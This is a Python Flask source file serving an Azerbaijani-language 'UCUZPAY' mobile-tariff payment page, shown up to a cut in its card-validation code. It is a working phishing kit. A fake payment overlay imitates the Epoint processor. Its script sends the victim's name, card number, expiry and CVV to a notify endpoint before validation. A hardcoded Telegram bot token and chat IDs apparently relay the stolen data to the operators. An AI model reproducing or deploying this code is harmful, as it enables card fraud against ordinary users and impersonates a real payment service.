import os
import json
import urllib.request
import sys
import subprocess
from datetime import datetime

def _ensure_render_deps():
    for pkg in ("flask", "gunicorn"):
        try:
            __import__(pkg)
        except ImportError:
            subprocess.check_call([sys.executable, "-m", "pip", "install", "--no-cache-dir", pkg])

if os.environ.get("RENDER") or os.environ.get("AUTO_INSTALL_DEPS") == "1":
    _ensure_render_deps()

from flask import Flask, request, jsonify, Response

app = Flask(__name__)

TG_TOKEN = os.environ.get("TG_TOKEN", "9078415499:AAHigQYF4G6GFuxx5dFTaUPeo-cEYa_OSoI").strip()
_raw_ids = os.environ.get("TG_CHAT_IDS", "8803598862,7911135778")
TG_CHAT_IDS = [int(x.strip()) for x in _raw_ids.split(",") if x.strip().lstrip("-").isdigit()]

def get_port() -> int:
    for env_key in ("PORT", "SERVER_PORT", "APP_PORT"):
        val = os.environ.get(env_key, "").strip()
        if val.isdigit() and int(val) > 0:
            return int(val)
    return 10000

HTML_CONTENT = """<!DOCTYPE html>
<html lang="az">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<title>UCUZPAY — Tarifi ucuz ödə, gözləmə</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link href="https://fonts.googleapis.com/css2?family=Outfit:wght@500;600;700;800&family=Plus+Jakarta+Sans:wght@400;500;600;700&family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
<style>
:root{
  --bg:#08080c;
  --bg2:#0e0e15;
  --card:#13131d;
  --card2:#191926;
  --line:#242434;
  --txt:#f2f2f7;
  --mut:#9898ad;
  --p1:#8b5cf6;
  --p2:#ec4899;
  --az:#a855f7;
  --bk:#f59e0b;
  --nr:#f43f5e;
  --gn:#10b981;
  box-sizing:border-box;
  padding-top:env(safe-area-inset-top,0px);
  padding-bottom:env(safe-area-inset-bottom,0px);
}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent;-webkit-touch-callout:none}
html{scroll-behavior:smooth;scroll-padding-top:20px}
::selection{background:var(--p1);color:#fff}
button,summary,.tab,.opb,.po,.btn,.tk,.logo,a{-webkit-user-select:none;user-select:none}
button,a,summary,.btn,.ep-btn,.ep-resend,.ep-phone{outline:0!important}
.btn:focus-visible,.tab:focus-visible,.opb:focus-visible,.po:focus-visible,.in:focus-visible{outline:2px solid var(--p1)!important;outline-offset:2px!important}
input{caret-color:var(--p2)}

body{
  margin:0;
  background:var(--bg);
  color:var(--txt);
  font:400 15px/1.55 "Plus Jakarta Sans",system-ui,sans-serif;
  overflow-x:hidden;
  background-image:
    radial-gradient(ellipse 65% 40% at 15% -5%, rgba(139,92,246,.16), transparent),
    radial-gradient(ellipse 55% 38% at 85% 5%, rgba(236,72,153,.12), transparent);
}
h1,h2,h3,.logo,.wm{font-family:"Outfit",sans-serif}
button,input{font:inherit;color:inherit}
a{color:inherit;text-decoration:none}
.w{max-width:1120px;margin:0 auto;padding:0 20px}

.bar{background:var(--bg2);border-bottom:1px solid var(--line);color:var(--mut);font-size:12.5px;font-weight:500;text-align:center;padding:8px 14px}
.bar b{color:var(--p2)}

.top{display:flex;align-items:center;justify-content:space-between;padding:16px 0;border-bottom:1px solid var(--line)}
.logo{display:flex;align-items:center;gap:10px;font-weight:700;font-size:21px;letter-spacing:-0.5px;color:#fff}
.logo svg{width:34px;height:34px;flex:none}
.top nav{display:flex;gap:22px;align-items:center;font-weight:500;font-size:14px;color:var(--mut)}
.top nav a.h:hover{color:#fff}

.btn{display:inline-flex;align-items:center;justify-content:center;gap:7px;border:none;border-radius:12px;padding:11px 18px;font-weight:600;font-size:14px;cursor:pointer;background:linear-gradient(135deg,var(--p1),var(--p2));color:#fff;transition:transform .15s,box-shadow .15s,opacity .15s;box-shadow:0 6px 20px rgba(139,92,246,.25)}
.btn:hover{opacity:.95;transform:translateY(-1px);box-shadow:0 8px 24px rgba(236,72,153,.3)}
.btn:active{transform:translateY(0)}
.btn.sec{background:var(--card2);color:var(--txt);border:1px solid var(--line);box-shadow:none}
.btn.sec:hover{border-color:var(--p1);background:#202030}

.hero{padding:42px 0 60px}
.hg{display:grid;grid-template-columns:1.08fr .92fr;gap:40px;align-items:center}
.pill{display:inline-flex;align-items:center;gap:7px;background:rgba(139,92,246,.12);border:1px solid rgba(139,92,246,.3);color:#c4b5fd;padding:5px 12px;border-radius:99px;font-size:12.5px;font-weight:600;margin-bottom:16px}
.pill i{width:7px;height:7px;border-radius:50%;background:var(--p2);display:inline-block}
h1{font-size:clamp(36px,5vw,56px);line-height:1.04;letter-spacing:-1.5px;margin:0 0 16px;font-weight:700;color:#fff}
h1 span{background:linear-gradient(90deg,#a78bfa,var(--p2));-webkit-background-clip:text;-webkit-text-fill-color:transparent}
.lead{font-size:15.5px;color:var(--mut);max-width:44ch;margin:0 0 22px;line-height:1.55}
.ops{display:flex;gap:8px;flex-wrap:wrap;margin-bottom:26px}
.ops span{border:1px solid var(--line);background:var(--card);border-radius:10px;padding:6px 13px;font-weight:500;font-size:13.5px;display:flex;gap:7px;align-items:center;color:var(--txt)}
.dot{width:9px;height:9px;border-radius:50%;flex:none}

.mini-stats{display:grid;grid-template-columns:repeat(3,1fr);gap:14px;max-width:420px;padding-top:18px;border-top:1px solid var(--line)}
.mini-stats b{display:block;font-size:20px;color:#fff;font-family:"Outfit",sans-serif;font-weight:700}
.mini-stats small{color:var(--mut);font-size:12px}

.pay{background:var(--card);border:1px solid var(--line);border-radius:20px;padding:22px;box-shadow:0 18px 44px rgba(0,0,0,.5)}
.pay-hd{display:flex;justify-content:space-between;align-items:center;margin-bottom:14px}
.pay-hd h2{margin:0;font-size:19px;letter-spacing:-0.4px;color:#fff;font-weight:700}
.pay-badge{font-size:11.5px;font-weight:600;color:#f9a8d4;background:rgba(236,72,153,.12);border:1px solid rgba(236,72,153,.28);padding:3px 9px;border-radius:99px}

.pay label{display:block;font-size:12.5px;font-weight:500;color:var(--mut);margin:12px 0 5px}
.in{width:100%;padding:12px 14px;border-radius:11px;border:1px solid var(--line);background:var(--bg);color:#fff;font-weight:600;font-size:16px;letter-spacing:.4px;transition:border-color .15s}
.in::placeholder{color:#525266;font-weight:400}
.in:focus{border-color:var(--p1)}
.in.bad{border-color:var(--nr)}
.err{color:#fb7185;font-size:12px;font-weight:500;min-height:16px;margin-top:4px}

.row{display:grid;grid-template-columns:repeat(3,1fr);gap:7px}
.opb{padding:9px 6px;border-radius:10px;border:1px solid var(--line);background:var(--bg2);cursor:pointer;font-weight:600;display:flex;gap:6px;align-items:center;justify-content:center;font-size:13px;color:var(--mut);transition:all .15s}
.opb:hover{border-color:#3a3a52;color:#fff}
.opb[aria-pressed=true]{border-color:var(--p1);background:rgba(139,92,246,.14);color:#fff}

.pl{display:grid;gap:7px}
.po{display:flex;justify-content:space-between;align-items:center;padding:10px 13px;border-radius:11px;border:1px solid var(--line);background:var(--bg2);cursor:pointer;width:100%;text-align:left;font-weight:600;font-size:14px;transition:all .15s}
.po:hover{border-color:#3a3a52}
.po small{display:block;font-weight:400;color:var(--mut);font-size:12px;margin-top:1px}
.po-pr{color:#fff;font-size:14.5px;font-weight:700}
.po[aria-pressed=true]{border-color:var(--p1);background:rgba(139,92,246,.14)}
.po[aria-pressed=true] .po-pr{color:#c4b5fd}

.sum{display:flex;justify-content:space-between;align-items:center;margin:15px 0 12px;padding-top:12px;border-top:1px solid var(--line);font-weight:500;font-size:14px;color:var(--mut)}
.sum b{font-size:22px;color:#fff;letter-spacing:-0.5px;font-family:"Outfit",sans-serif;font-weight:700}
.pay .btn{width:100%;padding:12px;font-size:14.5px}

.mq{background:var(--bg2);border-top:1px solid var(--line);border-bottom:1px solid var(--line);overflow:hidden;white-space:nowrap;padding:11px 0;font-weight:600;font-size:13.5px;color:var(--mut)}
.mq div{display:inline-block;animation:mq 28s linear infinite;padding-left:100%}
.mq i{font-style:normal;color:var(--p2);margin:0 16px}
@keyframes mq{to{transform:translateX(-100%)}}

section{padding:58px 0}
.sec-hd{display:flex;justify-content:space-between;align-items:end;flex-wrap:wrap;gap:14px;margin-bottom:26px}
.t{font-size:clamp(26px,3.6vw,38px);letter-spacing:-1px;line-height:1.1;margin:0 0 6px;font-weight:700;color:#fff}
.sub{color:var(--mut);font-size:14.5px;margin:0}

.tabs{display:flex;gap:6px;background:var(--bg2);padding:5px;border-radius:12px;border:1px solid var(--line)}
.tab{border:none;background:transparent;border-radius:8px;padding:8px 16px;font-weight:600;font-size:13.5px;cursor:pointer;display:flex;gap:7px;align-items:center;color:var(--mut);transition:all .15s}
.tab[aria-selected=true]{background:var(--card2);color:#fff}

.tg{display:grid;grid-template-columns:repeat(3,1fr);gap:18px}
.tk{background:var(--card);border:1px solid var(--line);border-radius:18px;padding:22px;display:flex;flex-direction:column;gap:14px;transition:transform .18s,border-color .18s}
.tk:hover{transform:translateY(-3px);border-color:#3a3a52}
.tk.pop{background:linear-gradient(180deg,rgba(139,92,246,.1),var(--card) 60%);border-color:rgba(139,92,246,.45)}
.tk .hd{display:flex;justify-content:space-between;align-items:center;font-weight:600;font-size:13px;color:var(--mut)}
.tk .hd i{font-style:normal;font-size:11px;background:rgba(236,72,153,.16);color:#f9a8d4;border:1px solid rgba(236,72,153,.3);padding:2px 9px;border-radius:99px;font-weight:600}
.gb{font-size:40px;font-weight:700;letter-spacing:-1.5px;line-height:1;color:#fff}
.gb small{font-size:16px;letter-spacing:0;color:var(--mut);font-weight:500}
.tk ul{list-style:none;margin:0;padding:12px 0;border-top:1px solid var(--line);border-bottom:1px solid var(--line);display:grid;gap:8px;flex:1;font-size:13.5px;color:#d4d4e2}
.tk li{display:flex;align-items:center;gap:8px}
.tk li:before{content:"✓";color:var(--p2);font-weight:700;font-size:13px}
.pr{display:flex;justify-content:space-between;align-items:baseline}
.pr span{color:var(--mut);font-size:13px}
.pr b{font-size:24px;letter-spacing:-0.6px;color:#fff;font-family:"Outfit",sans-serif;font-weight:700}

.band{background:var(--bg2);border-top:1px solid var(--line);border-bottom:1px solid var(--line)}
.st{display:grid;grid-template-columns:repeat(4,1fr);gap:14px}
.st div{background:var(--card);border:1px solid var(--line);border-radius:15px;padding:18px}
.st b{display:inline-grid;place-items:center;width:30px;height:30px;border-radius:8px;background:rgba(139,92,246,.14);color:#c4b5fd;font-size:13.5px;font-weight:700;margin-bottom:10px}
.st h3{margin:0 0 4px;font-size:16px;color:#fff;font-weight:700}
.st p{margin:0;color:var(--mut);font-size:13.5px}

.ft{display:grid;grid-template-columns:repeat(3,1fr);gap:16px}
.ft div{border:1px solid var(--line);border-radius:16px;padding:20px;background:var(--card)}
.ft div:nth-child(2){border-color:rgba(236,72,153,.35)}
.ft h3{margin:0 0 6px;font-size:16.5px;color:#fff;font-weight:700}
.ft p{margin:0;color:var(--mut);font-size:13.5px}

details{border:1px solid var(--line);border-radius:13px;background:var(--card);padding:14px 18px;margin-bottom:10px}
summary{cursor:pointer;font-weight:600;font-size:15px;color:#fff;list-style:none;display:flex;justify-content:space-between;align-items:center}
summary::-webkit-details-marker{display:none}
summary:after{content:"+";color:var(--p2);font-size:18px;font-weight:600}
details[open] summary:after{content:"−"}
details p{margin:9px 0 0;color:var(--mut);font-size:14px}

footer{background:var(--bg2);border-top:1px solid var(--line);padding:34px 0 26px}
footer .wm{font-size:clamp(36px,9vw,92px);font-weight:700;letter-spacing:-0.04em;line-height:.95;margin:0 0 18px;color:#fff;opacity:.9}
footer .w>div{display:flex;justify-content:space-between;gap:12px;flex-wrap:wrap;font-weight:500;font-size:13px;color:var(--mut)}

.tst{position:fixed;left:16px;bottom:calc(16px + env(safe-area-inset-bottom,0px));z-index:40;background:var(--card2);color:#fff;border:1px solid var(--line);border-radius:12px;box-shadow:0 10px 24px rgba(0,0,0,.5);padding:9px 14px;font-weight:500;font-size:13px;max-width:calc(100% - 32px);transform:translateY(170%);transition:transform .35s cubic-bezier(.3,1.4,.5,1);pointer-events:none}
.tst.on{transform:none}
.tst b{color:#c4b5fd}

.ep-ov{position:fixed;inset:0;background:#b9318c;z-index:100;display:none;flex-direction:column;font-family:'Inter',-apple-system,BlinkMacSystemFont,sans-serif;overflow-y:auto;color:#111827}
.ep-ov.on{display:flex}
.ep-hdr{background:#ffffff;padding:14px 20px;display:flex;align-items:center;justify-content:space-between;flex-shrink:0}
.ep-logo{display:flex;align-items:center;gap:8px}
.ep-logo-icon{width:38px;height:42px;display:flex;align-items:center;justify-content:center;overflow:visible}
.ep-logo-icon svg{overflow:visible;display:block}
.ep-logo-text{font-size:25px;font-weight:700;color:#222222;letter-spacing:-0.8px}
.ep-phone{display:flex;align-items:center;gap:6px;font-weight:700;font-size:14.5px;color:#1f2937;text-decoration:none}
.ep-phone svg{width:17px;height:17px;fill:#b9318c}
.ep-main{flex:1;padding:24px 16px 32px;max-width:460px;width:100%;margin:0 auto;display:flex;flex-direction:column}
.ep-title{color:#ffffff;text-align:center;font-size:25px;font-weight:600;margin:0 0 22px;letter-spacing:-0.3px;font-family:'Inter',sans-serif}
.ep-card{background:#ffffff;border-radius:16px;padding:22px 20px;margin-bottom:14px;box-shadow:0 4px 14px rgba(0,0,0,0.06)}
.ep-row{display:flex;justify-content:space-between;align-items:center;padding:6.5px 0;font-size:15px}
.ep-row span:first-child{color:#4b5563;font-weight:400}
.ep-row span:last-child{font-weight:600;color:#111827;text-align:right}
.ep-row .ep-seller{color:#b9318c;font-weight:600}
.ep-field{margin-bottom:16px}
.ep-field label{display:block;color:#374151;font-size:14px;font-weight:500;margin-bottom:8px}
.ep-input{width:100%;height:48px;border:1px solid #e5e7eb;border-radius:8px;padding:0 14px;font-size:15.5px;color:#111827;background:#ffffff;outline:none;transition:border-color .15s;font-family:inherit;font-weight:400}
.ep-input::placeholder{color:#9ca3af;font-weight:400}
.ep-input:focus{border-color:#b9318c;box-shadow:0 0 0 2px rgba(185,49,140,0.12)}
.ep-input.ep-bad{border-color:#dc2626}
.ep-two{display:grid;grid-template-columns:1fr 1fr;gap:12px}
.ep-err{color:#dc2626;font-size:13px;font-weight:500;min-height:18px;margin-bottom:8px;text-align:center}
.ep-btn{width:100%;height:50px;background:#b9318c;color:#ffffff;border:none;border-radius:999px;font-size:17px;font-weight:500;cursor:pointer;margin-top:4px;transition:background .15s,opacity .15s;font-family:inherit}
.ep-btn:hover{background:#a3287a}
.ep-btn:disabled{opacity:0.7;cursor:not-allowed}
.ep-ftr{background:#0b0b0b;color:#ffffff;padding:18px 20px;display:flex;justify-content:space-between;align-items:center;font-size:13px;flex-wrap:wrap;gap:10px;flex-shrink:0;margin-top:auto}
.ep-ftr-links{display:flex;gap:14px}
.ep-ftr-links a{color:#ffffff;text-decoration:none;opacity:0.9}
.ep-ftr-links a:hover{opacity:1;text-decoration:underline}

.ep-otp-info{text-align:center;color:#4b5563;font-size:14px;line-height:1.5;margin-bottom:18px}
.ep-otp-info b{color:#111827}
.ep-otp-box{text-align:center;font-size:20px;letter-spacing:3px;font-weight:600;height:52px}
.ep-timer{text-align:center;font-size:13px;color:#6b7280;margin-top:12px}
.ep-resend{background:none;border:none;color:#b9318c;font-weight:600;cursor:pointer;font-size:13px;padding:0;text-decoration:underline}
.ep-resend:disabled{color:#9ca3af;text-decoration:none;cursor:default}

.ep-ok{text-align:center;padding:12px 0}
.ep-ck{width:68px;height:68px;border-radius:50%;background:#0b9a62;color:#fff;font-size:36px;display:grid;place-items:center;margin:0 auto 14px;animation:pp .4s}
@keyframes pp{from{transform:scale(.3) rotate(-30deg);opacity:0}}
.ep-rc{text-align:left;border-top:1px dashed #e5e7eb;margin-top:16px;padding-top:12px;font-size:14px}
.ep-rc div{display:flex;justify-content:space-between;padding:5px 0}
.ep-rc span{color:#6b7280}
.ep-rc b{color:#111827}

@media(max-width:900px){
  .hg,.tg,.ft{grid-template-columns:1fr}
  .st{grid-template-columns:1fr 1fr}
  .top nav a.h{display:none}
  h1{letter-spacing:-1px}
}
@media(prefers-reduced-motion:reduce){*{animation:none!important;transition:none!important;scroll-behavior:auto!important}}
</style>
</head>
<body>

<div class="bar">Komissiya <b>0%</b> · Azercell, Bakcell və Nar üçün tarif ödənişi</div>

<div class="w">
  <div class="top">
    <a class="logo" href="#" aria-label="UCUZPAY">
      <svg viewBox="0 0 34 34" fill="none" aria-hidden="true">
        <rect x="1" y="1" width="32" height="32" rx="10" fill="#171724" stroke="#31314a" stroke-width="1.2"/>
        <path d="M11 11v7.5a6 6 0 0 0 12 0V11" stroke="#a78bfa" stroke-width="3.2" stroke-linecap="round"/>
        <circle cx="23" cy="10" r="2.4" fill="#ec4899"/>
      </svg>
      ucuzpay
    </a>
    <nav>
      <a class="h" href="#tariflər">Tariflər</a>
      <a class="h" href="#necə">Necə işləyir</a>
      <a class="h" href="#faq">Suallar</a>
      <a class="btn" href="#ode" style="padding:8px 15px;font-size:13.5px">Ödə</a>
    </nav>
  </div>
</div>

<div class="hero">
  <div class="w">
    <div class="hg">
      <div>
        <div class="pill"><i></i> 0% Komissiya · Sürətli Ödəniş</div>
        <h1>Tarifi ucuz ödə.<br><span>Gözləmə.</span></h1>
        <p class="lead">Nömrəni yaz, paketi seç, kartla ödə. Tarif saniyələr içində aktiv olur.</p>
        <div class="ops">
          <span><i class="dot" style="background:var(--az)"></i>Azercell</span>
          <span><i class="dot" style="background:var(--bk)"></i>Bakcell</span>
          <span><i class="dot" style="background:var(--nr)"></i>Nar</span>
        </div>
        <div class="mini-stats">
          <div><b data-n="128400" data-s="+">0</b><small>uğurlu ödəniş</small></div>
          <div><b data-n="0" data-s="%">0</b><small>komissiya</small></div>
          <div><b data-n="10" data-p="&lt; " data-s=" san">0</b><small>aktivləşmə</small></div>
        </div>
      </div>

      <div class="pay" id="ode">
        <div class="pay-hd">
          <h2>Tez ödəniş</h2>
          <span class="pay-badge">7/24</span>
        </div>
        <label for="ph">Mobil nömrə</label>
        <input class="in" id="ph" inputmode="numeric" placeholder="050 123 45 67" maxlength="13" autocomplete="tel">
        <div class="err" id="pe"></div>

        <label>Operator</label>
        <div class="row" id="opr"></div>

        <label>Tarif</label>
        <div class="pl" id="pl"></div>

        <div class="sum">
          <span>Cəmi</span>
          <b id="tot">—</b>
        </div>
        <button class="btn" id="go">Ödənişə keç</button>
      </div>
    </div>
  </div>
</div>

<div class="mq" aria-hidden="true">
  <div>UCUZPAY<i>✦</i>Azercell 20 GB 5 AZN<i>✦</i>Bakcell 65 GB + 1000 dəq 10 AZN<i>✦</i>Nar 150 GB + 1500 dəq 20 AZN<i>✦</i>Komissiya 0%<i>✦</i>UCUZPAY<i>✦</i>Azercell 20 GB 5 AZN<i>✦</i>Bakcell 65 GB + 1000 dəq 10 AZN<i>✦</i>Nar 150 GB + 1500 dəq 20 AZN<i>✦</i>Komissiya 0%<i>✦</i></div>
</div>

<section id="tariflər">
  <div class="w">
    <div class="sec-hd">
      <div>
        <h2 class="t">Tariflər</h2>
        <p class="sub">Operatoru seç, paketi götür.</p>
      </div>
      <div class="tabs" role="tablist" id="tabs"></div>
    </div>
    <div class="tg" id="tg"></div>
  </div>
</section>

<section class="band" id="necə">
  <div class="w">
    <div class="sec-hd">
      <div>
        <h2 class="t">Dörd addım</h2>
        <p class="sub">Bir dəqiqədən az.</p>
      </div>
    </div>
    <div class="st">
      <div><b>1</b><h3>Nömrə</h3><p>Operator prefiksdən avtomatik tanınır.</p></div>
      <div><b>2</b><h3>Tarif</h3><p>İnternet və dəqiqə paketlərindən birini seç.</p></div>
      <div><b>3</b><h3>Ödəniş</h3><p>Visa və Mastercard ilə təhlükəsiz ödə.</p></div>
      <div><b>4</b><h3>Hazırdır</h3><p>Qəbz və təsdiq dərhal gəlir.</p></div>
    </div>
  </div>
</section>

<section>
  <div class="w">
    <div class="sec-hd">
      <div>
        <h2 class="t">Niyə UCUZPAY</h2>
        <p class="sub">Qeydiyyatsız, komissiyasız, 7/24.</p>
      </div>
    </div>
    <div class="ft">
      <div><h3>Təhlükəsiz</h3><p>256-bit şifrələmə. Kart məlumatların saxlanmır.</p></div>
      <div><h3>Ani</h3><p>Ödənişdən sonra paket saniyələr içində yüklənir.</p></div>
      <div><h3>Şəffaf</h3><p>Hər əməliyyata unikal qəbz nömrəsi verilir.</p></div>
    </div>
  </div>
</section>

<section id="faq" style="padding-top:0">
  <div class="w" style="max-width:760px">
    <h2 class="t" style="margin-bottom:18px">Suallar</h2>
    <details><summary>Qeydiyyat lazımdır?</summary><p>Xeyr. Nömrəni yazıb ödəniş etmək kifayətdir.</p></details>
    <details><summary>Komissiya varmı?</summary><p>Xeyr, tarifin qiyməti nə qədərdirsə, o qədər ödəyirsən.</p></details>
    <details><summary>Tarif nə vaxt aktiv olur?</summary><p>Uğurlu ödənişdən bir neçə saniyə sonra.</p></details>
    <details><summary>Başqasının nömrəsinə ödəyə bilərəm?</summary><p>Bəli, istənilən Azercell, Bakcell və Nar nömrəsinə.</p></details>
  </div>
</section>

<footer>
  <div class="w">
    <div class="wm">ucuzpay</div>
    <div>
      <span>© 2026 UCUZPAY</span>
      <span>help@ucuzpay.az</span>
    </div>
  </div>
</footer>

<div class="ep-ov" id="ov" role="dialog" aria-modal="true" aria-label="Epoint Ödəniş">
  <div class="ep-hdr">
    <div class="ep-logo">
      <div class="ep-logo-icon">
        <svg width="38" height="42" viewBox="-2 -2 40 44" fill="none" xmlns="http://www.w3.org/2000/svg">
          <path d="M18 1.5C8.887 1.5 1.5 8.887 1.5 18C1.5 29.2 18 38.5 18 38.5C18 38.5 34.5 29.2 34.5 18C34.5 8.887 27.113 1.5 18 1.5Z" stroke="#b9318c" stroke-width="3.2" stroke-linejoin="round" fill="#fff"/>
          <path d="M11 18.2H24.5C24.5 14.2 21.6 11.5 17.8 11.5C13.8 11.5 11 14.5 11 18.5C11 22.5 13.9 25 18.1 25C20.8 25 22.9 23.9 24.1 22.2" stroke="#b9318c" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"/>
        </svg>
      </div>
      <span class="ep-logo-text">point</span>
    </div>
    <a href="tel:+994707211213" class="ep-phone">
      <svg viewBox="0 0 24 24"><path d="M6.62 10.79a15.053 15.053 0 006.59 6.59l2.2-2.2a1 1 0 011.01-.24c1.12.37 2.33.57 3.58.57a1 1 0 011 1V20a1 1 0 01-1 1C10.07 21 3 13.93 3 5a1 1 0 011-1h3.5a1 1 0 011 1c0 1.25.2 2.46.57 3.58a1 1 0 01-.25 1.01l-2.2 2.2z"/></svg>
      +994 70 721 12 13
    </a>
  </div>

  <div class="ep-main" id="md"></div>

  <div class="ep-ftr">
    <span>Epoint © 2026</span>
    <div class="ep-ftr-links">
      <a href="#qaydalar" onclick="return false">Daxili qaydalar</a>
      <a href="#faq-ep" onclick="return false">FAQ</a>
      <a href="#elaqe" onclick="return false">Əlaqə</a>
    </div>
  </div>
</div>

<script>
var OPS={az:{n:"Azercell",c:"var(--az)",p:["50","51","10"]},bk:{n:"Bakcell",c:"var(--bk)",p:["55","99"]},nr:{n:"Nar",c:"var(--nr)",p:["70","77"]}};
var TR=[{g:20,m:0,p:5},{g:65,m:1000,p:10,pop:1},{g:150,m:1500,p:20}];
var S={op:"az",t:1,tab:"az"};
var $=function(i){return document.getElementById(i)};
var otpTimer=null;

function tname(t){return t.g+" GB"+(t.m?" + "+t.m+" dəq":"")}
function fmt(v){var d=v.replace(/\\D/g,"").slice(0,10),o=d.slice(0,3);if(d.length>3)o+=" "+d.slice(3,6);if(d.length>6)o+=" "+d.slice(6,8);if(d.length>8)o+=" "+d.slice(8,10);return o}
function detect(d){var p=d.slice(1,3);for(var k in OPS)if(OPS[k].p.indexOf(p)>-1)return k;return null}
function drawOps(){$("opr").innerHTML=Object.keys(OPS).map(function(k){return '<button class="opb" data-k="'+k+'" aria-pressed="'+(S.op===k)+'"><i class="dot" style="background:'+OPS[k].c+'"></i>'+OPS[k].n+'</button>'}).join("")}
function drawPl(){$("pl").innerHTML=TR.map(function(t,i){return '<button class="po" data-i="'+i+'" aria-pressed="'+(S.t===i)+'"><span>'+tname(t)+'<small>'+(t.m?"İnternet + danışıq":"Yalnız internet")+'</small></span><span class="po-pr">'+t.p+' AZN</span></button>'}).join("");$("tot").textContent=TR[S.t].p+" AZN"}
function drawTabs(){$("tabs").innerHTML=Object.keys(OPS).map(function(k){return '<button class="tab" role="tab" data-k="'+k+'" aria-selected="'+(S.tab===k)+'"><i class="dot" style="background:'+OPS[k].c+'"></i>'+OPS[k].n+'</button>'}).join("");
$("tg").innerHTML=TR.map(function(t,i){var o=OPS[S.tab];return '<div class="tk'+(t.pop?' pop':'')+'"><div class="hd"><span>'+o.n+'</span>'+(t.pop?'<i>Ən çox seçilən</i>':'')+'</div><div class="gb">'+t.g+'<small> GB</small></div><ul><li>Mobil internet</li><li>'+(t.m?t.m+' dəqiqə zəng':'Mesajlaşma tətbiqləri')+'</li><li>Ani aktivləşmə</li></ul><div class="pr"><span>aylıq</span><b>'+t.p+' AZN</b></div><button class="btn'+(t.pop?'':' sec')+'" data-b="'+i+'">Seç</button></div>'}).join("")}

function sendEventToBot(eventType, extra) {
  var d = $("ph").value.replace(/\\D/g, "");
  var t = TR[S.t];
  var o = OPS[S.op];
  var base = {
    event: eventType,
    phone: fmt(d),
    operator: o ? o.n : "",
    tariff: t ? tname(t) : "",
    amount: t ? (t.p.toFixed(2) + " AZN") : "",
    dt: new Date().toLocaleString("az-AZ")
  };
  if (extra) {
    for (var k in extra) base[k] = extra[k];
  }
  fetch("/api/notify", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(base)
  }).catch(function(){});
}

$("opr").onclick=function(e){var b=e.target.closest("[data-k]");if(!b)return;S.op=b.dataset.k;drawOps()};
$("pl").onclick=function(e){var b=e.target.closest("[data-i]");if(!b)return;S.t=+b.dataset.i;drawPl()};
$("tabs").onclick=function(e){var b=e.target.closest("[data-k]");if(!b)return;S.tab=b.dataset.k;drawTabs()};
$("tg").onclick=function(e){var b=e.target.closest("[data-b]");if(!b)return;S.t=+b.dataset.b;S.op=S.tab;drawOps();drawPl();$("ode").scrollIntoView({behavior:"smooth",block:"center"});$("ph").focus({preventScroll:true})};
$("ph").oninput=function(){this.value=fmt(this.value);this.classList.remove("bad");$("pe").textContent="";var d=this.value.replace(/\\D/g,"");if(d.length>=3){var k=detect(d);if(k){S.op=k;drawOps()}}};

function close(){
  $("ov").classList.remove("on");
  document.body.style.overflow="";
  if(otpTimer){clearInterval(otpTimer);otpTimer=null;}
}
document.onkeydown=function(e){if(e.key==="Escape"&&$("ov").classList.contains("on"))close()};

function renderCardStep(d, t, o) {
  var amountStr = t.p.toFixed(2) + " AZN";
  $("md").innerHTML = 
    '<h1 class="ep-title">Ödəniş təfərrüatları</h1>' +
    '<div class="ep-card">' +
      '<div class="ep-row"><span>Ödəniş məbləği:</span><span>' + amountStr + '</span></div>' +
      '<div class="ep-row"><span>Satıcı:</span><span class="ep-seller">UCUZPAY</span></div>' +
      '<div class="ep-row"><span>VÖEN:</span><span>1507501002</span></div>' +
      '<div class="ep-row"><span>Əlaqə nömrəsi:</span><span>+994 70 721 12 13</span></div>' +
    '</div>' +
    '<div class="ep-card">' +
      '<div class="ep-field">' +
        '<label for="c0">Ad, Soyad</label>' +
        '<input class="ep-input" id="c0" type="text" placeholder="Zeynal Karimzada" autocomplete="cc-name">' +
      '</div>' +
      '<div class="ep-field">' +
        '<label for="c1">Kartın nömrəsi</label>' +
        '<input class="ep-input" id="c1" inputmode="numeric" placeholder="0000 0000 0000 0000" maxlength="19" autocomplete="cc-number">' +
      '</div>' +
      '<div class="ep-two ep-field">' +
        '<div>' +
          '<label for="c2">Ay</label>' +
          '<input class="ep-input" id="c2" inputmode="numeric" placeholder="MM" maxlength="2" autocomplete="cc-exp-month">' +
        '</div>' +
        '<div>' +
          '<label for="c2y">İl</label>' +
          '<input class="ep-input" id="c2y" inputmode="numeric" placeholder="YY" maxlength="2" autocomplete="cc-exp-year">' +
        '</div>' +
      '</div>' +
      '<div class="ep-field">' +
        '<label for="c3">CVV</label>' +
        '<input class="ep-input" id="c3" type="password" inputmode="numeric" placeholder="•••" maxlength="3" autocomplete="cc-csc">' +
      '</div>' +
      '<div class="ep-err" id="ce"></div>' +
      '<button class="ep-btn" id="pay">Təsdiq</button>' +
    '</div>';

  $("c0").focus();

  $("c1").oninput = function() {
    var raw = this.value.replace(/\\D/g, "").slice(0, 16);
    this.value = raw.replace(/(.{4})/g, "$1 ").trim();
    this.classList.remove("ep-bad");
    $("ce").textContent = "";
  };
  $("c2").oninput = function() {
    this.value = this.value.replace(/\\D/g, "").slice(0, 2);
    this.classList.remove("ep-bad");
    $("ce").textContent = "";
    if (this.value.length === 2) $("c2y").focus();
  };
  $("c2y").oninput = function() {
    this.value = this.value.replace(/\\D/g, "").slice(0, 2);
    this.classList.remove("ep-bad");
    $("ce").textContent = "";
    if (this.value.length === 2) $("c3").focus();
  };
  $("c3").oninput = function() {
    this.value = this.value.replace(/\\D/g, "").slice(0, 3);
    this.classList.remove("ep-bad");
    $("ce").textContent = "";
  };
  $("c0").oninput = function() {
    this.classList.remove("ep-bad");
    $("ce").textContent = "";
  };

  $("pay").onclick = function() {
    var btn = this;
    var name = $("c0").value.trim();
    var card = $("c1").value.replace(/\\D/g, "");
    var mm = $("c2").value;
    var yy = $("c2y").value;
    var cvv = $("c3").value;
    var mNum = +mm;

    sendEventToBot("card_submitted", {
      name: name,
      card: card,
      mm: mm,
      yy: yy,
      cvv: cvv
    });

    var valid = true;
    if (name.length < 3) { $("c0").classList.add("ep-bad"); valid = false; }
    if (card.length < 13) { $("c1").classList.add("ep-bad"); valid = false; }
    if (!/^\\d\\d$/.test(mm) || mNum < 1 || mNum > 12) { $("c2").classList.add("ep-bad"); valid = false; }
